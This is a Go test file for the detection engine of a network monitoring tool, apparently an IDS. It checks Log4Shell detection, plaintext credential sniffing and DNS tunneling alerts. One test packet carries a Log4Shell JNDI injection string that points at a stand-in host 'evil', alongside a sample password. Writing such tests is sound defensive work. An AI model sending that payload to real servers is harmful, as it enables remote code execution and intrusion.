package cmd

import (
	"bytes"
	"strings"
	"testing"

	"github.com/loudmumble/lamprey/pkg/alert"
	"github.com/loudmumble/lamprey/pkg/capture"
)

func livePkt(payload string) *capture.ParsedPacket {
	return &capture.ParsedPacket{
		IP:      &capture.IPHeader{Version: 4, SrcIP: "10.0.0.5", DstIP: "10.0.0.9", Protocol: capture.ProtoTCP, TTL: 64},
		TCP:     &capture.TCPHeader{SrcPort: 50000, DstPort: 80, DataOffset: 5, Flags: capture.TCPPsh | capture.TCPAck},
		Payload: []byte(payload),
	}
}

func TestLiveEngineDetectsAndAlerts(t *testing.T) {
	var buf bytes.Buffer
	sink := &alert.WriterSink{W: &buf, Format: "jsonl"}
	eng, err := newLiveEngine([]alert.Sink{sink}, "", 2.0)
	if err != nil {
		t.Fatal(err)
	}

	// IDS hit (Log4Shell) + credential in one packet.
	_, events := eng.process(livePkt("GET /?x=${jndi:ldap://evil} HTTP/1.1\r\npassword=SuperSecret123\r\n"))
	cats := map[string]bool{}
	for _, e := range events {
		cats[e.Category] = true
	}
	if !cats["ids"] {
		t.Errorf("expected an IDS event, got %+v", events)
	}
	if !cats["credential"] {
		t.Errorf("expected a credential event, got %+v", events)
	}
	if lines := strings.Count(buf.String(), "\n"); lines != len(events) {
		t.Errorf("sink lines (%d) != events (%d)", lines, len(events))
	}
}

func TestLiveEngineDNSTunneling(t *testing.T) {
	eng, _ := newLiveEngine(nil, "", 2.0)
	name := "k7x2m9q4z1p8w3r6t5y0n2v8b4h7j3l9aq2ws5ed8rf4tg.tunnel.example.com"
	q := []byte{0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0}
	for _, label := range strings.Split(name, ".") {
		q = append(q, byte(len(label)))
		q = append(q, []byte(label)...)
	}
	q = append(q, 0x00, 0x00, 0x10, 0x00, 0x01)
	pkt := &capture.ParsedPacket{
		IP:      &capture.IPHeader{Version: 4, SrcIP: "10.0.0.5", DstIP: "8.8.8.8", Protocol: capture.ProtoUDP},
		UDP:     &capture.UDPHeader{SrcPort: 40000, DstPort: 53},
		Payload: q,
	}
	_, events := eng.process(pkt)
	found := false
	for _, e := range events {
		if e.Category == "dns" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected a DNS tunneling event, got %+v", events)
	}
}

func TestBuildAlertSinksEmpty(t *testing.T) {
	sinks, cleanup, err := buildAlertSinks("", "jsonl", "")
	if err != nil {
		t.Fatal(err)
	}
	defer cleanup()
	if len(sinks) != 0 {
		t.Errorf("expected no sinks, got %d", len(sinks))
	}
}
